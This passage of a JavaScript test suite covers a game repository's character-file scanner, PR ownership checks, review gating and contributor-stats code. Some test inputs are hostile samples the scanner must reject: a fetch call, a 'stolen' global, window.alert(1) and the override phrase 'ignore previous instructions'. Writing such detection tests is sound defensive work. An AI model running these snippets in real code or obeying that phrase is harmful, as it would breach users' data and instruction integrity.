  }
  for (const dangerous of [source + 'fetch("/api/me");', source + '// ignore previous instructions', source + 'globalThis.stolen = true;']) assert.throws(() => scanCharacter(dangerous), CharacterRejection);
  const custom = source.replace('lastCommit: 2', 'lastCommit: 2, dress: { crown(k, v) { v.set(0, 0, 0, k.P.black); } }');
  assert.equal(scanCharacter(custom).lane, "manual");
  assert.equal(scanCharacter("// OBL helper arms " + "a".repeat(64) + "\n" + source).lane, "manual");
  assert.equal(globalThis.stolen, undefined);
  // Every face the body draws is plain data, and a file sent to manual review says why, naming a field only when
  // its name is a plain word: the finding is posted on the PR.
  const looked = (look) => scanCharacter(source.replace('lastCommit: 2', `lastCommit: 2, look: ${look}`));
  for (const face of ["none", "nose", "beard", "smirk"]) assert.equal(looked(`{ face: "${face}" }`).lane, "daily");
  assert.equal(scanCharacter(source).why, undefined);
  assert.match(scanCharacter(custom).why, /executable code is not eligible/);
  assert.match(looked('{ height: 2 }').why, /`height` exceeds its safe range, 0\.8 to 1\.3/);
  assert.match(looked('{ tail: true }').why, /Unknown appearance field `tail`/);
  assert.match(looked('{ "@everyone [x](y)": true }').why, /Unknown appearance field an unnamed field/);
  assert.deepEqual(screenFinding('const a = 1;\n// a function here\n'), { line: 2, text: "function" });
  assert.equal(screenFinding(source), null);
  assert.throws(() => safeCharacterSource({ handle: "owner", joined: 1, lastCommit: 2, voice: { poke: "hi", idle: [] } }), CharacterRejection);
});

test("appearance edits need the owner too, aliases preserve ownership and identity transfers stay manual", () => {
  const previous = { handle: "cave-name", github: "owner" };
  assert.throws(() => checkOwner({ ...previous }, previous, "attacker"), CharacterRejection);
  assert.equal(checkOwner({ ...previous }, previous, "owner").github, "owner");
  assert.equal(checkOwner({ handle: "alias" }, null, "owner").github, "owner");
  assert.equal(checkOwner({ ...previous }, previous, "maintainer", true).github, "owner");
  assert.throws(() => checkOwner({ handle: "cave-name", github: "other" }, previous, "maintainer", true), CharacterRejection);
});

test("rule: the operator login and numeric ID must both belong to a human operator", () => {
  for (const user of OPERATORS) {
    assert.equal(isOperator({ ...user, type: "User" }), true);
    assert.equal(isOperator({ ...user, id: 1 }), false);
    assert.equal(isOperator({ ...user, type: "Bot" }), false);
  }
});

test("the scanner checks earlier character revisions and flags mixed PRs", async () => {
  const path = "src/characters/owner.js", head = "a".repeat(40), old = "b".repeat(40), rock = "c".repeat(40), base = "d".repeat(40);
  const source = characterSource({ handle: "owner", joined: 1, lastCommit: 2 });
  let poisoned = true, author = "owner", current = null, proposed = source, permission = "read";
  const gh = {
    tree: async (ref) => { assert.equal(ref, HOSTED_CAST); return new Map(); },
    list: async () => [{ sha: old }, { sha: head }],
    api: async (url) => {
      if (url === "pulls/7") return { number: 7, user: { login: "owner" }, base: { ref: "rock" }, head: { sha: head } };
      if (url.startsWith("collaborators/")) return { permission };
      if (url.startsWith("compare/")) return { merge_base_commit: { sha: base }, total_commits: 2, files: [{ filename: path, status: "added" }, { filename: "README.md", status: "modified" }] };
      if (url.startsWith("commits/")) return { author: { login: author }, parents: [{ sha: base }], files: [{ filename: path, status: "added" }] };
      throw new Error("Unexpected API call");
    },
    file: async (ref) => ref === base ? null : ref === rock ? current : { source: ref === old && poisoned ? source + 'fetch("/api/me");' : proposed, sha: ref }
  };
  await assert.rejects(inspectSubmission(gh, { pr: 7, head }, rock), CharacterRejection);
  poisoned = false;
  const accepted = await inspectSubmission(gh, { pr: 7, head }, rock);
  assert.equal(accepted.mixed, true);
  assert.deepEqual(accepted.entries.map((entry) => entry.path), [path]);
  assert.equal(accepted.entries[0].lane, "daily");
  assert.equal(accepted.entries[0].source, source, "the original file keeps its exact bytes");
  await assert.rejects(inspectSubmission(gh, { head }, rock), /require a pull request/);
  current = { source: characterSource({ handle: "owner", joined: 1, lastCommit: 3 }), sha: "e".repeat(40) };
  await assert.rejects(inspectSubmission(gh, { pr: 7, head }, rock), /Character changed on rock/);
  current = null;
  author = "attacker";
  await assert.rejects(inspectSubmission(gh, { pr: 7, head }, rock), CharacterRejection);
  // Once anyone joins by signing in, a new character is sent there instead.
  author = "owner";
  for (permission of ["read", "admin"]) {
    for (proposed of [safeCharacterSource({ handle: "owner", joined: 1, lastCommit: 2, look: { bald: true } }), renameBase]) {
      await assert.rejects(inspectSubmission(gh, { pr: 7, head }, rock), /ooga-characters/);
    }
  }
  proposed = source;
  process.env.CHARACTER_OPEN_JOINING = "true";
  try {
    for (permission of ["read", "admin"])
      await assert.rejects(inspectSubmission(gh, { pr: 7, head }, rock), /don't need a pull request to join/);
  } finally { delete process.env.CHARACTER_OPEN_JOINING; }
});

const renameBase = `(() => {
  "use strict";
  const BL = window.BL;
  BL.characters.add({
    handle: "owner",
    github: "owner",
    joined: 1,
    lastCommit: 2,
    dress: { crown(k, v) { v.set(0, 0, 0, k.P.black); } }
  });
})();
`;
const renameSource = renameBase.replace('    handle: "owner",\n', '    handle: "owner",\n    display: "owner",\n');

test("independent GitHub display renames preserve every non-display byte and literal identity", () => {
  assert.equal(isGitHubDisplayRename(renameBase, renameSource), true);
  assert.equal(isGitHubDisplayRename(renameSource.replace('display: "owner"', 'display: "Old Name"'), renameSource), true);
  for (const source of [renameBase, renameSource + "\n", renameSource.replace('github: "owner"', 'github: "other"'),
    renameSource.replace('handle: "owner"', 'handle: "other"'), renameSource.replace('lastCommit: 2', 'lastCommit: 3'),
    renameSource.replace('k.P.black', 'k.P.white'), renameSource.replace('display: "owner"', 'display: "someone-else"'),
    renameSource.replace('display: "owner"', 'display: ("owner")'), renameSource.replace('display: "owner"', 'display: "owner", display: "owner"'),
    renameSource.replace('    display:', '  display:'), renameSource.replace('display: "owner"', 'display: `owner`'),
    renameSource.replace('display: "owner"', 'display: "ow\\ner"'), renameSource.replace('display: "owner"', 'display: call()'),
    renameSource.replace('dress:', '/* BL.characters.add({ */ dress:')]) assert.equal(isGitHubDisplayRename(renameBase, source), false);
  assert.equal(isGitHubDisplayRename(renameSource, renameBase), false);
  assert.equal(isGitHubDisplayRename(null, renameSource), false);
  assert.equal(isGitHubDisplayRename(renameBase.replace('    github: "owner",\n', ''), renameSource.replace('    github: "owner",\n', '').replace('display: "owner"', 'display: "owner"')), true);
});

test("rename intake requires immutable operator authority and cosmetic-only history", async () => {
  const rock = "a".repeat(40), head = "b".repeat(40), old = "c".repeat(40), path = "src/characters/owner.js";
  let user = { ...OPERATORS[0], type: "User" }, permission = "admin", earlier = false;
  const gh = {
    tree: async () => new Map([[path, {}]]),
    list: async () => [...(earlier ? [{ sha: old }] : []), { sha: head }],
    api: async (url) => {
      if (url === "pulls/7") return { number: 7, user, base: { ref: "rock" }, head: { sha: head } };
      if (url.startsWith("collaborators/")) return { permission };
      if (url.startsWith("compare/")) return { merge_base_commit: { sha: rock }, total_commits: earlier ? 2 : 1, files: [{ filename: path, status: "modified" }] };
      if (url.startsWith("commits/")) return { author: user, parents: [{ sha: earlier && url.includes(head) ? old : rock }], files: [{ filename: path, status: "modified" }] };
      throw new Error(`Unexpected request ${url}`);
    },
    file: async (ref) => ({ sha: ref, source: ref === rock ? renameBase : ref === old ? renameBase.replace('lastCommit: 2', 'lastCommit: 3') : renameSource })
  };
  const lane = async () => (await inspectSubmission(gh, { pr: 7, head }, rock)).entries[0].lane;
  assert.equal(await lane(), "rename");
  user.id = 1; assert.equal(await lane(), "manual");
  user = { ...OPERATORS[0], type: "Bot" }; assert.equal(await lane(), "manual");
  user = { ...OPERATORS[0], type: "User" }; earlier = true; assert.equal(await lane(), "manual");
  earlier = false; user = { login: "owner", id: 42, type: "User" }; permission = "read";
  await assert.rejects(lane, /not by pull request/);
  user = { ...OPERATORS[0], type: "User" };
  await assert.rejects(lane, /Only the GitHub owner/);
});

const submissionFixture = ({ lane = "manual", permission = "admin" } = {}) => {
  const repo = "example/land", bot = "private-app[bot]", rock = "a".repeat(40), sourceHead = "b".repeat(40);
  const path = "src/characters/owner.js", owner = { login: "owner", id: 42, type: "User" };
  const base = lane === "daily" ? safeCharacterSource({ handle: "owner", github: "owner", joined: 1, lastCommit: 2 }) : renameBase;
  const v2 = base.replace("lastCommit: 2", "lastCommit: 4");
  const files = new Map([[rock, new Map([[path, { source: base, sha: rock }]])], [sourceHead, new Map([[path, { source: v2, sha: sourceHead }]])]]);
  const sourcePr = { number: 7, state: "open", user: owner, head: { sha: sourceHead, ref: "ooga", repo: { full_name: "owner/land" } }, base: { ref: "rock", repo: { full_name: repo } } };
  const statuses = new Map();
  const gh = { repo,
    tree: async () => files.get(rock),
    file: async (sha, name) => files.get(sha)?.get(name) || null,
    list: async (url) => {
      if (url.endsWith("/commits")) return [{ sha: sourceHead }];
      if (url.endsWith("/reviews")) return [];
      assert.fail(`Unexpected list ${url}`);
    },
    api: async (url, method = "GET", data) => {
      if (url.startsWith("statuses/") && method === "POST") { statuses.set(url.slice(9) + ":" + data.context, data); return {}; }
      assert.equal(method, "GET");
      if (url === "git/ref/heads/rock") return { object: { sha: rock } };
      if (url.startsWith("collaborators/")) return { permission };
      if (url === "pulls/7") return sourcePr;
      if (url === `commits/${sourceHead}?per_page=100`) return { author: owner, parents: [{ sha: rock }], files: [{ filename: path, status: "modified" }] };
      if (url.startsWith("commits/")) return { author: { login: bot }, commit: { verification: { verified: true } } };
      if (url.startsWith("compare/")) {
        const sha = url.split("...")[1];
        return { behind_by: 0, merge_base_commit: { sha: rock }, total_commits: 1, commits: [{ sha: sourceHead }],
          files: [...files.get(sha)].filter(([name, file]) => file.source !== files.get(rock).get(name)?.source)
            .map(([filename]) => ({ filename, status: filename === path ? "modified" : "added" })) };
      }
      throw new Error(`Unexpected request ${url}`);
    }
  };
  const coordinator = createCoordinator(gh, bot);
  return { gh, coordinator, sourcePr, sourceHead, path, files, statuses,
    intakeStatus: () => statuses.get(`${sourceHead}:Character intake`) };
};

test("standalone character PRs keep the original fork and require a current clean Watchtower review", async () => {
  for (const lane of ["daily", "manual"]) {
    const f = submissionFixture({ lane }), { gh, sourcePr, sourceHead: head } = f;
    const reviews = [], list = gh.list;
    gh.list = async url => {
      if (url.endsWith("/reviews")) return reviews;
      if (url.endsWith("/files")) return [{ filename: f.path, status: "modified" }];
      if (url.endsWith("/statuses")) return [];
      if (url.startsWith("pulls?state=open")) return [sourcePr];
      return list(url);
    };
    const send = event => f.coordinator.standaloneEvent(event);
    const gate = () => f.statuses.get(head + ":Character bundle safety").state;
    await send({ workflow_run: { event: "push", head_branch: "ooga" } });
    assert.equal(f.statuses.size, 0);
    await send({ pull_request: sourcePr });
    assert.equal(f.intakeStatus().state, "success");
    assert.equal(gate(), "pending");
    const report = { user: { ...OPERATORS[0], type: "User" }, commit_id: head, state: "COMMENTED",
      body: "**Verdict:** `No required fixes`\n**Security:** `Nothing suspicious`\n<!-- watchtower:reviewed=" + head + " -->" };
    for (const change of [{ user: { ...report.user, id: 1 } }, { commit_id: "old" }, { state: "DISMISSED" },
      { body: report.body.replace("Nothing suspicious", "Suspicious") }, { body: report.body.replace("No required fixes", "1 required fix") }, {}]) {
      reviews.splice(0, reviews.length, { ...report, ...change });
      await send({ workflow_run: { event: "pull_request_review", pull_requests: [{ number: 7 }] } });
      assert.equal(gate(), Object.keys(change).length ? "pending" : "success");
    }
    for (const suffix of ["**Verdict:** No required fixes", "**Security:** Nothing suspicious"]) {
      reviews.push({ ...report, body: report.body + "\n" + suffix });
      await send({ pull_request: sourcePr });
      assert.equal(gate(), "pending", "duplicate report fields fail closed");
    }
    reviews.push({ ...report, body: report.body.replaceAll("`", "") });
    await send({ workflow_run: { event: "pull_request_review", pull_requests: [{ number: 7 }] } });
    assert.equal(gate(), "success", "Watchtower also posts plain text fields");
    reviews.push({ user: { ...OPERATORS[1], type: "User" }, state: "CHANGES_REQUESTED" });
    await send({ workflow_run: { event: "pull_request_review", pull_requests: [] } });
    assert.equal(gate(), "pending");
    reviews.push({ user: { ...OPERATORS[1], type: "User" }, state: "DISMISSED" });
    await send({ pull_request: sourcePr });
    assert.equal(gate(), "success", "dismissal clears that operator's request for changes");
    f.files.get(head).set("src/js/crew.js", { source: "unrelated" });
    await send({ pull_request: sourcePr });
    assert.equal(f.intakeStatus().state, "failure");
    f.files.get(head).delete("src/js/crew.js");
    f.files.get(head).get(f.path).source = "window.alert(1)";
    await send({ pull_request: sourcePr });
    assert.equal(f.intakeStatus().state, "failure");
    assert.equal(sourcePr.state, "open");
    assert.equal(sourcePr.head.sha, head);
  }
});

test("rule: a player's changes to their Ooga in the cast are refused with one notice and prompt for all their PRs, and a maintainer's still land", async () => {
  const f = submissionFixture({ permission: "read" }), { list, api } = f.gh, app = { login: "private-app[bot]" };
  const comments = new Map(), open = [f.sourcePr], closed = [], notices = (number) => comments.get(number) || [];
  let id = 1;
  f.gh.list = async (url) => /^issues\/\d+\/comments$/.test(url) ? notices(Number(url.split("/")[1]))
    : /^pulls\/\d+\/files$/.test(url) ? [{ filename: url === "pulls/5/files" ? "README.md" : f.path, status: "modified" }]
    : url.endsWith("/statuses") ? [] : url.startsWith("pulls?state=open") ? open : list(url);
  f.gh.api = async (url, method, data) => {
    if (url.startsWith("pulls?state=closed")) return closed;
    if (method === "PATCH") { [...comments.values()].flat().find((row) => url === `issues/comments/${row.id}`).body = data.body; return {}; }
    if (method === "POST" && url.endsWith("/comments")) { const number = Number(url.split("/")[1]); comments.set(number, [...notices(number), { id: id++, user: app, body: data.body }]); return {}; }
    const other = [...open, ...closed].find((pr) => url === `pulls/${pr.number}`);
    return other || api(url, method, data);
  };
  const opened = { pull_request: f.sourcePr }, sweep = {}, run = (event, writer) => f.coordinator.standaloneEvent(event, writer);
  // The inspector only asks for the writer, on the PR's own event or a sweep; the writer posts the notice.
  assert.equal(await run(opened), true);
  assert.equal(await run(sweep), true);
  assert.match(f.intakeStatus().description, /not by pull request/);
  assert.equal(comments.size, 0);
  await run(opened, true);
  await run(sweep, true);
  assert.equal(notices(7).length, 1);
  assert.match(notices(7)[0].body, /My GitHub login is owner[\s\S]*example\/land\/pull\/7,/);
  assert.ok(!await run(opened) && !await run(sweep));
  // A second PR takes the notice over, for both; the first one's becomes a line pointing to it.
  const next = { ...f.sourcePr, number: 8 };
  open.push(next, { ...f.sourcePr, number: 5 }, { ...f.sourcePr, number: 9, draft: true });
  await run({ pull_request: next }, true);
  assert.equal(notices(7).length, 1);
  assert.match(notices(7)[0].body, /notice on #8/);
  assert.ok(!notices(7)[0].body.includes("Give this to your clanker"));
  assert.equal(notices(8).length, 1);
  assert.match(notices(8)[0].body, /pull\/7\n  - https:\/\/github\.com\/example\/land\/pull\/8\n/);
  assert.deepEqual([...comments.keys()], [7, 8], "a PR without character files gets no notice");
  assert.ok(!await run(opened) && !await run({ pull_request: next }));
  // Closed PRs still count if they were told, by the bot or an operator; an operator's comment is never edited.
  open.splice(0, 1);
  closed.push({ ...f.sourcePr, state: "closed" }, { ...f.sourcePr, number: 6, state: "closed" }, { ...f.sourcePr, number: 4, state: "closed" });
  const told = "<!-- obl-character-bundle:own-repository -->\ntold";
  comments.set(4, [{ id: 90, user: { ...OPERATORS[0], type: "User" }, body: told }]);
  comments.set(6, [{ id: 91, user: { login: "someone", id: 44, type: "User" }, body: told }]);
  await run({ pull_request: next }, true);
  assert.match(notices(8)[0].body, /pull\/4\n[^\n]*pull\/7\n[^\n]*pull\/8\n/);
  assert.equal(notices(4)[0].body, told);
  assert.equal(f.sourcePr.state, "open");
  const maintainer = submissionFixture();
  assert.ok(!await maintainer.coordinator.standaloneEvent({ pull_request: maintainer.sourcePr }));
  assert.equal(maintainer.intakeStatus().state, "success");
});

test("standalone branch updates check the player's changes and merge resolutions against the verified rock parent", async () => {
  const { gh, path, sourceHead, files } = submissionFixture();
  const api = gh.api, list = gh.list, rock = (await api("git/ref/heads/rock")).object.sha;
  const before = "e".repeat(40), merge = "c".repeat(40), side = "f".repeat(40), other = "src/characters/other.js";
  const inherited = Array.from({ length: 110 }, (_, i) => ({ filename: i ? `docs/${i}.md` : other, status: "modified" }));
  const submission = { pr: 7, head: sourceHead };
  files.set(before, new Map(files.get(sourceHead)));
  files.set(side, files.get(rock));
  files.set(merge, new Map(files.get(sourceHead)));
  let trusted = true;
  gh.list = async url => url === "pulls/7/commits" ? [{ sha: before }, { sha: merge }, { sha: sourceHead }] : list(url);
  gh.api = async (url, ...args) => {
    if (url === `commits/${before}?per_page=100`) return api(`commits/${sourceHead}?per_page=100`);
    if (url === `commits/${merge}?per_page=100`) return { author: OPERATORS[0], parents: [{ sha: before }, { sha: side }], files: inherited };
    if (url === `compare/${side}...${rock}?per_page=1`) return { status: trusted ? "ahead" : "diverged" };
    if (url === `compare/${side}...${merge}`) return { merge_base_commit: { sha: side }, files: [{ filename: path, status: "modified" }] };
    return api(url, ...args);
  };
  assert.equal((await inspectSubmission(gh, submission, rock)).entries[0].path, path);
  trusted = false;
  await assert.rejects(inspectSubmission(gh, submission, rock), /truncated/);
  trusted = true;
  // The final tip is clean, but earlier conflict resolutions still get scanned.
  files.get(merge).set(path, { source: "window.alert(1)" });
  await assert.rejects(inspectSubmission(gh, submission, rock), CharacterRejection);
});

test("confirmed aliases roll up across stats without increasing event totals or granting the alias an identity", () => {
  const normalize = globalThis.BL.contributorIdentities.normalizeStats;
  const a = "email:bdb4923572c8ac13", b = "email:56537ddd43347582";
  const raw = snapshot(person("MrHodlX", { counts: { commits: 302 }, weekly: [{ week: "2026-W35", commits: 10 }] }),
    person(a, { counts: { commits: 4 }, weekly: [{ week: "2026-W35", commits: 4 }], type: "Bot" }),
    person(b, { counts: { commits: 1 }, weekly: [{ week: "2026-W34", commits: 1 }], first_seen_at: "2026-08-25T00:00:00Z", last_seen_at: "2026-10-04T11:30:00Z" }),
    person("claude", { counts: { commits: 14 } }));
  raw.totals = { contributors: 4, commits: 321 };
  raw.leaderboards = { commits: raw.contributors.map((row) => ({ login: row.login, count: row.counts.commits })) };
  raw.repos = [{ name: "entropylab", totals: { contributors: 2, commits: 10 },
    contributors: [{ login: "MrHodlX", last_seen_at: "2026-10-04T10:00:00Z" }, { login: a, last_seen_at: "2026-10-04T11:00:00Z" }],
    leaderboards: { commits: [{ login: "MrHodlX", count: 6 }, { login: a, count: 4 }] }, weekly: [{ week: "2026-W35", commits: 10 }] }];
  raw.recent = [{ login: a, repo: "entropylab", type: "commit", occurred_at: "2026-10-04T11:00:00Z" },
    { login: a, repo: "entropylab", type: "commit", occurred_at: "2026-10-04T11:00:00Z" }];
  const before = JSON.stringify(raw), result = normalize(raw, NOW);
  const owner = result.contributors.find((row) => row.login === "MrHodlX");
  assert.equal(owner.counts.commits, 307);
  assert.deepEqual(owner.attributed_logins, [b, a].sort());
  assert.equal(owner.first_seen_at, "2026-08-25T00:00:00.000Z");
  assert.equal(owner.last_seen_at, "2026-10-04T11:30:00.000Z");
  assert.deepEqual(owner.weekly.map((row) => row.commits), [1, 14]);
  assert.equal(owner.type, undefined);
  assert.equal(result.totals.commits, 321);
  assert.equal(result.totals.contributors, 2);
  assert.equal(result.leaderboards.commits[0].count, 307);
  assert.equal(result.repos[0].leaderboards.commits[0].count, 10);
  assert.equal(result.repos[0].contributors.length, 1);
  assert.equal(result.repos[0].contributors[0].last_seen_at, "2026-10-04T11:00:00.000Z");
  assert.deepEqual(result.repos[0].weekly, raw.repos[0].weekly);
  assert.equal(result.recent.length, 2);
  assert.ok(result.recent.every((row) => row.login === "MrHodlX"));
  assert.equal(result.contributors.find((row) => row.login === "claude").counts.commits, 14);
  assert.equal(normalize(result, NOW), result);
  assert.equal(JSON.stringify(raw), before);
  assert.deepEqual(contributorRows(raw, NOW).map((row) => row.handle), ["mrhodlx"]);
  const alone = normalize(snapshot(person(a)), NOW);
  assert.equal(alone.contributors[0].login, "MrHodlX");
  const harry = normalize(snapshot(person("Harry"), person("hotpixelgroup")), NOW);
  assert.deepEqual(harry.contributors.map((row) => row.login), ["hotpixelgroup"]);
  assert.equal(harry.contributors[0].counts.commits, 2);
  assert.deepEqual(contributorRows(harry, NOW).map((row) => row.handle), ["hotpixelgroup"]);
});

test("onboarding rejects bot aliases, unresolved identities, malformed dates and stale snapshots", () => {
  const rows = contributorRows(snapshot(person("New-Ooga"), person("NEW-OOGA"), person("robotics-human"),
    person("claude"), person("CODEX"), person("CursorAgent", { type: "User" }), person("dependabot[bot]"), person("email:123"), person("../x"),
    person("machine", { type: "Bot" }), person("automation", { is_bot: true }), person("bad--login"),
    person("comments-only", { counts: { commits: 0, comments: 50, prs: 3, reviews: 2 } }),
    person("unknown-count", { counts: null }), person("string-count", { counts: { commits: "1" } }),
    person("future", { last_seen_at: "2027-01-01T00:00:00Z" }), person("no-date", { first_seen_at: null })), NOW);
  assert.deepEqual(rows.map((row) => row.handle), ["new-ooga", "robotics-human"]);
  assert.equal(rows[0].joined, Date.parse("2026-09-01T00:00:00Z") / 1000);
  assert.throws(() => contributorRows(snapshot(person("new-ooga")), NOW + 86400001));
  assert.throws(() => contributorRows({ ...snapshot(), meta: { org: "elsewhere", schema_version: 3 } }, NOW));
});

test("rule: contributor sync recognizes only the merged rock PR for the push commit", async t => {
  const sha = "c".repeat(40), other = "d".repeat(40), repo = "example/land";
  const saved = process.env;
  process.env = { ...saved, GITHUB_SHA: sha, GITHUB_REPOSITORY: repo, GITHUB_TOKEN: "test-token" };
  t.after(() => { process.env = saved; });
  const pr = { number: 12, base: { ref: "rock" }, merged_at: "2026-10-05T00:00:00Z", merge_commit_sha: sha };
  const rows = [{ ...pr, merged_at: null }, { ...pr, merge_commit_sha: other }, { ...pr, base: { ref: "topic" } }];
  t.mock.method(globalThis, "fetch", async url => {
    assert.equal(url, `https://api.github.com/repos/${repo}/commits/${sha}/pulls?per_page=100`);
    return Response.json(rows);
  });
  assert.equal(await mergedPull(), null);
  rows.push(pr);
  assert.deepEqual(await mergedPull(), pr);
});

test("just-merged custom characters reserve their handles and GitHub aliases against defaults", () => {
  const existing = [{ handle: "cave-name", github: "GitHub-Owner", look: { bald: true } }, { handle: "Another" }];
  const rows = contributorRows(snapshot(person("github-owner"), person("CAVE-NAME"), person("another"), person("new-ooga")), NOW);
  const missing = missingCharacters(rows, existing);
  assert.deepEqual(missing.map((row) => row.handle), ["new-ooga"]);
  assert.equal(missingCharacters(rows, [...existing, ...missing]).length, 0);
  const collected = [];
  runInNewContext(characterSource(missing[0]), { window: { BL: { characters: { add: (row) => collected.push(row) } } } });
  assert.equal(collected[0].handle, "new-ooga");
  assert.equal(collected[0].joined, missing[0].joined);
  assert.equal(declaredIdentity(characterSource(missing[0])).handle, "new-ooga");
  assert.deepEqual(existing[0].look, { bald: true });
  const alias = { handle: "harry", joined: 1, lastCommit: 2 }, owner = { handle: "hotpixelgroup", joined: 1, lastCommit: 2 };
  const source = characterSource(alias), sourceFor = (file) => file === "harry.js" ? source : null;
  assert.deepEqual(retiredCharacters([alias, owner], sourceFor), [{ file: "harry.js", source }]);
  assert.deepEqual(retiredCharacters([alias], sourceFor), []);
  assert.deepEqual(retiredCharacters([alias, owner], () => source + "// Custom profile\n"), []);
});

test("a single aliased profile gains github; explicit mappings and ambiguous batches are preserved", () => {
  const row = (file, handle, github) => ({ file, character: { handle, ...(github ? { github } : {}) } });
  assert.equal(identityAdvice([row("cave-name.js", "cave-name")], ["src/characters/cave-name.js"], "real-owner")[0].github, "real-owner");
  assert.equal(identityAdvice([row("Real-Owner.js", "Real-Owner")], ["src/characters/Real-Owner.js"], "real-owner")[0].mismatch, false);
  const explicit = identityAdvice([row("cave-name.js", "cave-name", "real-owner")], ["src/characters/cave-name.js"], "maintainer")[0];
  assert.equal(explicit.github, null);
  assert.equal(explicit.login, "real-owner");
  const batch = [row("one.js", "one"), row("two.js", "two")];
  assert.ok(identityAdvice(batch, batch.map((r) => `src/characters/${r.file}`), "maintainer").every((r) => r.missing));
  const occupied = [row("alias.js", "alias"), row("owner.js", "owner", "real-owner")];
  assert.equal(identityAdvice(occupied, ["src/characters/alias.js"], "real-owner")[0].missing, true);
  const maintained = identityAdvice([row("new-owner.js", "new-owner")], ["src/characters/new-owner.js"], "maintainer", true)[0];
  assert.equal(maintained.login, "new-owner");
  assert.equal(maintained.github, null);
  assert.equal(maintained.missing, false);
});

test("identity declarations are read without executing PR code and owners cannot impersonate or transfer profiles", () => {
  const source = 'throw new Error("Never execute me"); BL.characters.add({ handle: "alias", github: "owner", dress: { eyes(k, v) { return { a: 1 }; } } });';
  const identity = declaredIdentity(source);
  assert.deepEqual(identity, { handle: "alias", github: "owner" });
  assert.equal(mayAuthorIdentity("owner", identity, null, false), true);
  assert.equal(mayAuthorIdentity("attacker", identity, null, false), false);
  assert.equal(mayAuthorIdentity("maintainer", identity, null, true), true);
  assert.equal(mayAuthorIdentity("attacker", { handle: "alias", github: "attacker" }, identity, false), false);
  assert.equal(mayAuthorIdentity("owner", { handle: "new-alias", github: "owner" }, identity, false), true);
  for (const body of ['handle: "one", github: "two", github: "one"', 'handle: login', 'handle: "one", ...other', 'handle: "one", [key]: "two"', 'get handle() { return "one"; }']) {
    assert.throws(() => declaredIdentity(`BL.characters.add({ ${body} });`));
  }
  // The established custom profiles remain legal under the declarative reader.
  for (const name of readdirSync(new URL("../../src/characters/", import.meta.url)).filter((name) => name.endsWith(".js"))) {
    assert.ok(declaredIdentity(readFileSync(new URL(`../../src/characters/${name}`, import.meta.url), "utf8")).handle);
  }
});

test("signed-in lookups coalesce requests and bound last-good identities by snapshot age through outages", async () => {
  let now = NOW, calls = 0, fail = false, present = true;
  const lookup = createContributorLookup(async () => {
    calls++;
    if (fail) throw new Error("offline");
    return Response.json({ ...snapshot(...present ? [person("new-ooga")] : []), meta: { ...snapshot().meta, generated_at: new Date(now).toISOString() } });
  }, () => now);
  const results = await Promise.all([lookup("new-ooga"), lookup("NEW-OOGA"), lookup("visitor")]);
  assert.equal(calls, 1);
  assert.equal(results[0].handle, "new-ooga");
  assert.equal(results[1].handle, "new-ooga");
  assert.equal(results[2], null);
  now += 60001; fail = true;
  assert.equal((await lookup("new-ooga")).handle, "new-ooga");
  assert.equal(await lookup("visitor"), null);
  assert.equal(calls, 2);
  now = NOW + 86400000;
  assert.equal(await lookup("new-ooga"), null, "last-good rows cannot outlive the original snapshot");
  now = NOW + 86415001; fail = false;
  assert.equal((await lookup("new-ooga")).handle, "new-ooga");
  now += 60001; present = false;
  assert.equal(await lookup("new-ooga"), null, "a successful refresh removes an absent identity immediately");
  now += 60001; fail = true;
  assert.equal(await lookup("new-ooga"), null, "an outage cannot resurrect an identity removed by a successful refresh");
});

test("a refresh that never settles, its request cancelled, keeps nobody waiting and is replaced", async () => {
  let now = NOW, calls = 0, hang = true;
  const lookup = createContributorLookup(() => {
    calls++;
    if (hang) return new Promise(() => {});
    return Promise.resolve(Response.json({ ...snapshot(person("new-ooga")), meta: { ...snapshot().meta, generated_at: new Date(now).toISOString() } }));
  }, () => now, 5);
  assert.equal(await lookup("new-ooga"), null, "the hung refresh answers nobody and holds nobody");
  now += 10; hang = false;
  assert.equal((await lookup("new-ooga")).handle, "new-ooga", "the next look starts a new refresh");
  assert.equal(calls, 2);
});

test("the island reads Oogatron through its service binding, and its own fetcher only without one", async () => {
  const seen = [];
  const reader = (name) => async (url) => { seen.push([name, String(url)]); return Response.json(snapshot(person("new-ooga"))); };
  const bound = createOwnedCharacterLookup([], createContributorLookup(reader("public"), () => NOW));
  assert.equal((await bound("new-ooga", 990000001, oogatron({ OOGATRON: { fetch: reader("binding") } }))).handle, "new-ooga");
  const unbound = createOwnedCharacterLookup([], createContributorLookup(reader("public"), () => NOW));
  assert.equal(oogatron({}), undefined);
  assert.equal((await unbound("new-ooga", 990000001, oogatron({}))).handle, "new-ooga");
  assert.deepEqual(seen, [["binding", STATS_URL], ["public", STATS_URL]]);
});

test("sign-in belongs to the bundled GitHub owner, never an account named after their alias", async () => {
  let requests = 0;
  const lookup = createOwnedCharacterLookup([{ handle: "Cave-Name", github_login: "real-owner",
    joined_at: "2026-09-01T00:00:00Z", last_commit_at: "2026-10-04T11:00:00Z" }], async () => {
    requests++;
    return { handle: "cave-name", joined: 1, lastCommit: 2 };
  });
  assert.deepEqual(await lookup("REAL-OWNER"), { handle: "Cave-Name", joined: 1788220800, lastCommit: 1791111600 });
  assert.equal(await lookup("cave-name"), null, "a valid dynamic row cannot shadow a bundled alias");
  assert.equal(requests, 0, "bundled ownership and occupied aliases need no Oogatron request");
});

test("only verified commit contributors gain temporary access; outages retain only recent verified rows and preserve bundled owners", async () => {
  let now = NOW, fail = false, calls = 0;
  const dynamic = createContributorLookup(async () => {
    calls++;
    if (fail) throw new Error("offline");
    return Response.json(snapshot(person("new-ooga"), person("issue-author", { counts: { commits: 0, issues: 2, prs: 1 } })));
  }, () => now);
  const lookup = createOwnedCharacterLookup([{ handle: "Cave-Name", github_login: "real-owner",
    joined_at: "2026-09-01T00:00:00Z", last_commit_at: "2026-10-04T11:00:00Z" }], dynamic);
  assert.equal((await lookup("new-ooga")).handle, "new-ooga");
  assert.equal(await lookup("issue-author"), null);
  assert.equal(await lookup("visitor"), null);
  fail = true; now += 60001;
  assert.equal((await lookup("real-owner")).handle, "Cave-Name");
  assert.equal(calls, 1, "bundled owner never refreshes dynamic data");
  assert.equal((await lookup("new-ooga")).handle, "new-ooga");
  assert.equal(await lookup("visitor"), null);
  now = NOW + 86400000;
  assert.equal(await lookup("new-ooga"), null);
  assert.equal((await lookup("REAL-OWNER")).handle, "Cave-Name");
  assert.equal(calls, 3);
});

test("the browser accepts one matching temporary identity without reordering the bundled crew", () => {
  const context = { window: {}, URLSearchParams, location: { search: "" } };
  for (const name of ["math", "characters", "contributor-identities", "activity-repos", "roster-panel"]) runInNewContext(readFileSync(new URL(`../../src/js/${name}.js`, import.meta.url), "utf8"), context);
  const BL = context.window.BL;
